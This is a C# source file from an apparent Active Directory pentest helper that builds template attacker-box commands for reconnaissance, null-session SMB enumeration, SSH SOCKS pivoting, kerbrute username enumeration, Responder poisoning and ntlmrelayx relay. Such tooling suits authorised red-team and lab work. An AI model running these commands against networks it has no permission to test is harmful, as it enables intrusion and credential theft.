using System.Collections.Generic;

namespace AD_Commander.Generators;

// Builds example "pre-AD" commands for the attacker box (Kali / bash). These are NOT AD commands and
// AD Commander does not run them - it only shows the typical steps that come BEFORE you have an AD
// foothold (recon, initial access, pivot, username enum). Once you have a user list or a credential,
// the rest of the tool takes over. Values left blank are shown as <placeholders>.
public static class ExternalGenerator
{
    public static string Generate(
        string step,
        string target,
        string key,
        string user,
        string host,
        string range,
        string domain,
        string dc,
        string userList,
        string iface,
        string targets)
    {
        List<string> lines = new List<string>();
        lines.Add("# Pre-AD (attacker box / Kali, bash). Example commands - adapt to your target.");
        lines.Add("# These run OUTSIDE AD Commander; the tool resumes once you have a username list or a credential.");
        lines.Add("");

        string t = Or(target, "<target>");

        switch (step)
        {
            case "Recon / port scan":
                lines.Add($"nmap -sC -sV -p- -oN scan.txt {t}");
                break;

            case "SMB enum (no creds)":
                lines.Add($"netexec smb {t} -u '' -p ''");
                lines.Add($"smbclient -L //{t}/ -N");
                break;

            case "SSH SOCKS pivot":
                lines.Add("# Tunnel into the internal net through a foothold host, then run tools via proxychains.");
                lines.Add($"ssh -i {Or(key, "<key>")} -D 1080 {Or(user, "<user>")}@{Or(host, "<host>")}");
                lines.Add("# then add this line to /etc/proxychains4.conf:  socks5 127.0.0.1 1080");
                break;

            case "Scan via proxychains":
                lines.Add($"proxychains -q nmap -sT -Pn {Or(range, "<internal-range>")}");
                break;

            case "Username enum (kerbrute)":
                lines.Add($"kerbrute userenum -d {Or(domain, "<domain>")} --dc {Or(dc, "<dc>")} {Or(userList, "<userlist>")}");
                break;

            case "LLMNR/NBT poisoning (Responder)":
                lines.Add($"sudo responder -I {Or(iface, "<interface>")}");
                break;

            case "NTLM relay (ntlmrelayx)":
                lines.Add($"ntlmrelayx.py -tf {Or(targets, "<targets.txt>")} -smb2support");
                break;

            default:
                lines.Add("# Select a step.");
                break;
        }

        return string.Join("\r\n", lines);
    }

    private static string Or(string value, string placeholder) => value.Length > 0 ? value : placeholder;
}
